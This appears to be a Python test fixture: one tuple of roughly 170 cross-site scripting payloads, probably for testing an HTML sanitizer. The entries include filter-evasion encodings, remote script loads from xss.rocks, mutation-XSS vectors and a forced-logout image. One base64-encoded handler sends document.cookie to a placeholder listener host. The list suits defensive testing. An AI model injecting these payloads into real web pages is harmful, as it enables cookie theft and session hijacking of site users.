XSS_PAYLOADS = (
    "<SCRIPT SRC=https://cdn.jsdelivr.net/gh/Moksh45/host-xss.rocks/index.js></SCRIPT>",
    "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"`/+/onmouseover=1/"
    "+/[*/[]/+alert(42);//'>",
    '\\<a onmouseover="alert(document.cookie)"\\>xxs link\\</a\\>',
    "\\<a onmouseover=alert(document.cookie)\\>xxs link\\</a\\>",
    '<IMG """><SCRIPT>alert("XSS")</SCRIPT>"\\>',
    "<img src=x onerror=alert(String.fromCharCode(88,83,83))>",
    '<a href="javascript:alert(String.fromCharCode(88,83,83))">Click Me!</a>',
    "<IMG SRC=# onmouseover=\"alert('xxs')\">",
    "<IMG SRC= onmouseover=\"alert('xxs')\">",
    "<IMG onmouseover=\"alert('xxs')\">",
    '<IMG SRC=/ onerror="alert(String.fromCharCode(88,83,83))"></img>',
    '<img src=x onerror="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114'
    "&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116"
    '&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041">',
    "<IMG SRC=\"javascript:alert('XSS');\">",
    "<IMG SRC=javascript:alert('XSS')>",
    "<IMG SRC=JaVaScRiPt:alert('XSS')>",
    "<IMG SRC=javascript:alert(&quot;XSS&quot;)>",
    "<IMG SRC=`javascript:alert(\"RSnake says, 'XSS'\")`>",
    "<IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>",
    "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;"
    "&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>",
    "<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112"
    "&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088"
    "&#0000083&#0000083&#0000039&#0000041>",
    "<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74"
    "&#x28&#x27&#x58&#x53&#x53&#x27&#x29>",
    "<IMG SRC=\"jav\tascript:alert('XSS');\">",
    "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">",
    "<IMG SRC=\"jav&#x0A;ascript:alert('XSS');\">",
    "<IMG SRC=\"jav&#x0D;ascript:alert('XSS');\">",
    "<IMG SRC=\"jav\nascript:alert('XSS');\">",
    '<IMG SRC=java\0script:alert("XSS")>',
    "<IMG SRC=\" &#14; javascript:alert('XSS');\">",
    '<SCRIPT/XSS SRC="http://xss.rocks/xss.js"></SCRIPT>',
    '<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert("XSS")>',
    '<SCRIPT/SRC="http://xss.rocks/xss.js"></SCRIPT>',
    '<<SCRIPT>alert("XSS");//\\<</SCRIPT>',
    "<SCRIPT SRC=http://xss.rocks/xss.js?< B >",
    "<SCRIPT SRC=//xss.rocks/.j>",
    "<IMG SRC=\"`<javascript:alert>`('XSS')\"",
    "<IMG SRC=\"('XSS')\"",
    "<iframe src=http://xss.rocks/scriptlet.html <",
    "\";alert('XSS');//",
    "</script><script>alert('XSS');</script>",
    '</TITLE><SCRIPT>alert("XSS");</SCRIPT>',
    '<INPUT TYPE="IMAGE" SRC="javascript:alert(\'XSS\');">',
    "<BODY BACKGROUND=\"javascript:alert('XSS')\">",
    "<IMG DYNSRC=\"javascript:alert('XSS')\">",
    "<IMG LOWSRC=\"javascript:alert('XSS')\">",
    "<STYLE>li {list-style-image: url(\"javascript:alert('XSS')\");}</STYLE><UL><LI>XSS</br>",
    "<IMG SRC='vbscript:msgbox(\"XSS\")'>",
    '<IMG SRC="livescript:[code]">',
    "<svg/onload=alert('XSS')>",
    "Set.constructor`alert\\x28document.domain\\x29`",
    "<BODY ONLOAD=alert('XSS')>",
    "<BGSOUND SRC=\"javascript:alert('XSS');\">",
    "<BR SIZE=\"&{alert('XSS')}\">",
    '<LINK REL="stylesheet" HREF="javascript:alert(\'XSS\');">',
    '<LINK REL="stylesheet" HREF="http://xss.rocks/xss.css">',
    "<STYLE>@import'http://xss.rocks/xss.css';</STYLE>",
    '<META HTTP-EQUIV="Link" Content="<http://xss.rocks/xss.css>; REL=stylesheet">',
    '<STYLE>BODY{-moz-binding:url("http://xss.rocks/xssmoz.xml#xss")}</STYLE>',
    "<STYLE>@im\\port'\\ja\\vasc\\ript:alert(\"XSS\")';</STYLE>",
    "<IMG STYLE=\"xss:expr/*XSS*/ession(alert('XSS'))\">",
    'exp/*<A STYLE=\'no\\xss:noxss("*//*");xss:ex/*XSS*//*/*/pression(alert("XSS"))\'>',
    "<STYLE TYPE=\"text/javascript\">alert('XSS');</STYLE>",
    "<STYLE>.XSS{background-image:url(\"javascript:alert('XSS')\");}</STYLE><A CLASS=XSS></A>",
    '<STYLE type="text/css">BODY{background:url("javascript:alert(\'XSS\')")}</STYLE>',
    "<XSS STYLE=\"xss:expression(alert('XSS'))\">",
    '<XSS STYLE="behavior: url(xss.htc);">',
    "¼script¾alert(¢XSS¢)¼/script¾",
    '<META HTTP-EQUIV="refresh" CONTENT="0;url=javascript:alert(\'XSS\');">',
    '<META HTTP-EQUIV="refresh" CONTENT="0;url=data:text/html base64,'
    'PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K">',
    '<META HTTP-EQUIV="refresh" CONTENT="0; URL=http://;URL=javascript:alert(\'XSS\');">',
    "<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>",
    '<IFRAME SRC=# onmouseover="alert(document.cookie)"></IFRAME>',
    "<FRAMESET><FRAME SRC=\"javascript:alert('XSS');\"></FRAMESET>",
    "<TABLE BACKGROUND=\"javascript:alert('XSS')\">",
    "<TABLE><TD BACKGROUND=\"javascript:alert('XSS')\">",
    "<DIV STYLE=\"background-image: url(javascript:alert('XSS'))\">",
    "<DIV STYLE=\"background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061'\\0029\">",
    "<DIV STYLE=\"width: expression(alert('XSS'));\">",
    "<!--[if gte IE 4]><SCRIPT>alert('XSS');</SCRIPT><![endif]-->",
    "<BASE HREF=\"javascript:alert('XSS');//\">",
    '<OBJECT TYPE="text/x-scriptlet" DATA="http://xss.rocks/scriptlet.html"></OBJECT>',
    '<EMBED SRC="data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dHA6Ly93d3cudzMub3JnLzIw'
    'MDAvc3ZnIj48L3N2Zz4=" type="image/svg+xml" AllowScriptAccess="always"></EMBED>',
    '<HTML><BODY><?xml:namespace prefix="t" ns="urn:schemas-microsoft-com:time">'
    '<?import namespace="t" implementation="#default#time2"><t:set attributeName="innerHTML" '
    'to="XSS<SCRIPT DEFER>alert("XSS")</SCRIPT>"></BODY></HTML>',
    '<SCRIPT SRC="http://xss.rocks/xss.jpg"></SCRIPT>',
    "<!--#exec cmd=\"/bin/echo '<SCR'\"--><!--#exec cmd=\"/bin/echo 'IPT SRC=x></SCRIPT>'\"-->",
    "<? echo('<SCR)'; echo('IPT>alert(\"XSS\")</SCRIPT>'); ?>",
    '<IMG SRC="http://www.thesiteyouareon.com/somecommand.php?somevariables=maliciouscode">',
    '<HEAD><META HTTP-EQUIV="CONTENT-TYPE" CONTENT="text/html; charset=UTF-7"> </HEAD>'
    "+ADw-SCRIPT+AD4-alert('XSS');+ADw-/SCRIPT+AD4-",
    '<SCRIPT a=">" SRC="httx://xss.rocks/xss.js"></SCRIPT>',
    '<SCRIPT =">" SRC="httx://xss.rocks/xss.js"></SCRIPT>',
    '<SCRIPT "a=\'>\'" SRC="httx://xss.rocks/xss.js"></SCRIPT>',
    '<SCRIPT a=`>` SRC="httx://xss.rocks/xss.js"></SCRIPT>',
    '<SCRIPT>document.write("<SCRI");</SCRIPT>PT SRC="httx://xss.rocks/xss.js"></SCRIPT>',
    '<A HREF="http://66.102.7.147/">XSS</A>',
    '<A HREF="//www.google.com/">XSS</A>',
    '<A HREF="h\ntt  p://6\t6.000146.0x7.147/">XSS</A>',
    '<Img src = x onerror = "javascript: window.onerror = alert; throw XSS">',
    '<Video> <source onerror = "javascript: alert (XSS)">',
    '<Input value = "XSS" type = text>',
    '<applet code="javascript:confirm(document.cookie);">',
    '<isindex x="javascript:" onmouseover="alert(XSS)">',
    '"></SCRIPT>">\'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>',
    '"><img src="x:x" onerror="alert(XSS)">',
    '<object data="javascript:alert(XSS)">',
    "<ScRipT>alert(1)</ScRipT>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<details open ontoggle=alert(1)>",
    '<audio src="https://evil.example/a.mp3" onloadstart=alert(1)></audio>',
    "<audio src=x onerror=alert(1)>",
    "<video><source src=//evil.example/a onerror=alert(1)></video>",
    '<img src="media:x" srcset="https://evil.example/x.png 1x">',
    '<img src="//evil.example/x.png">',
    '<img src="/api/v1/auth/logout">',
    '<img src="data:image/svg+xml,<svg onload=alert(1)>">',
    '<img src="media:javascript:alert(1)">',
    '<img src="media:../../auth/logout">',
    '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 '
    'onerror=alert(1)&gt;">',
    '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
    '<math><annotation-xml encoding="text/html"><style><img src=x onerror=alert(1)></style>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    "<template><img src=x onerror=alert(1)></template>",
    "<textarea><img title='</textarea><img src=x onerror=alert(1)>'>",
    "<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
    "<svg><a xlink:href=javascript:alert(1)><text>x</text></a></svg>",
    '<form action="javascript:alert(1)"><button formaction="javascript:alert(2)">x</button>',
    "<select><img src=x onerror=alert(1)></select>",
    "<plaintext><img src=x onerror=alert(1)>",
    "<!--><img src=x onerror=alert(1)>-->",
    "<![CDATA[><img src=x onerror=alert(1)>]]>",
    "<img/src='x'/onerror='alert(1)'>",
    "<p style='position:fixed;inset:0' id=x name=x is=x slot=x part=x>overlay</p>",
    "<SCRIPT SRC=https://example.com/xss-test.js></SCRIPT>",
    (
        '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#10'
        '8;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">Click Me!</a>'
    ),
    (
        '<a href="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#000010'
        "5&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#00000"
        '40&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041">Click Me</a>'
    ),
    (
        '<a href="&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&'
        '#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29">Click Me</a>'
    ),
    "<a href=\"jav\tascript:alert('XSS');\">Click Me</a>",
    "<a href=\"jav&#x09;ascript:alert('XSS');\">Click Me</a>",
    "<a href=\"jav&#x0A;ascript:alert('XSS');\">Click Me</a>",
    "<a href=\"jav&#x0D;ascript:alert('XSS');\">Click Me</a>",
    "<a href=\" &#14;  javascript:alert('XSS');\">Click Me</a>",
    "\\\";alert('XSS');//",
    (
        '<STYLE\xa0type="text/css">BODY{background:url("javascript:alert(\'XSS\')")}</STYLE>\n<'
        'STYLE type="text/css">BODY{background:url("<javascript:alert>(\'XSS\')")}</STYLE>'
    ),
    (
        "<DIV\xa0STYLE=\"background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063"
        "\\0072\\0069\\0070\\0074\\003a\\0061\\006c\\0065\\0072\\0074\\0028.1027\\0058.1053\\0053\\0027"
        "\\0029'\\0029\">"
    ),
    (
        '<EMBED\xa0SRC="data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dH\xa0A6Ly93d3cudzMub'
        "3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcv\xa0MjAwMC9zdmciIHhtbG5zOnhsaW5r"
        "PSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hs\xa0aW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHd"
        "pZHRoPSIxOTQiIGhlaWdodD0iMjAw\xa0IiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcm"
        'lwdCI+YWxlcnQoIlh\xa0TUyIpOzwvc2NyaXB0Pjwvc3ZnPg=="\xa0type="image/svg+xml"\xa0AllowScrip'
        'tAccess="always"></EMBED>'
    ),
    '<SCRIPT\xa0a=">"\xa0\'\'\xa0SRC="httx://xss.rocks/xss.js"></SCRIPT>',
    '<SCRIPT\xa0a=">\'>"\xa0SRC="httx://xss.rocks/xss.js"></SCRIPT>',
    '<A\xa0HREF="http://%77%77%77%2E%67%6F%6F%67%6C%65%2E%63%6F%6D">XSS</A>',
    '<A\xa0HREF="http://1113982867/">XSS</A>',
    '<A\xa0HREF="http://0x42.0x0000066.0x7.0x93/">XSS</A>',
    '<A\xa0HREF="http://0102.0146.0007.00000223/">XSS</A>',
    (
        "<img\xa0onload=\"eval(atob('ZG9jdW1lbnQubG9jYXRpb249Imh0dHA6Ly9saXN0ZXJuSVAvIitkb2N1"
        "bWVudC5jb29raWU='))\">"
    ),
    '<A\xa0HREF="http://google.com/">XSS</A>',
    '<A\xa0HREF="http://www.google.com./">XSS</A>',
    "<A\xa0HREF=\"javascript:document.location='http://www.google.com/'\">XSS</A>",
    '<A\xa0HREF="http://www.google.com/ogle.com/">XSS</A>',
    (
        '<a href="/share?content_type=1&title=This is a regular title&amp;content_type=1;'
        'alert(1)">Share</a>'
    ),
    "<DIV\xa0STYLE=\"background-image:\xa0url(\x01javascript:alert('XSS'))\">",
    (
        '<XML\xa0ID="xss"><I><B><IMG\xa0SRC="javas<!--\xa0-->cript:alert(\'XSS\')"></B></I></XML>\n<S'
        'PAN\xa0DATASRC="#xss"\xa0DATAFLD="B"\xa0DATAFORMATAS="HTML"></SPAN>'
    ),
    (
        '<XML\xa0SRC="xsstest.xml"\xa0ID=I></XML>\n<SPAN\xa0DATASRC=#I\xa0DATAFLD=C\xa0DATAFORMATAS=HTML>'
        "</SPAN>"
    ),
    "/?param=<javascript:alert(document.cookie>)",
    "/?param=<data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=",
    ("<svg><script xlink:href=data&colon;,window.open('https://www.google.com/')></script"),
    "<script x> alert(1) </script 1=2",
    "&#96;`${alert``}`&#96;",
)
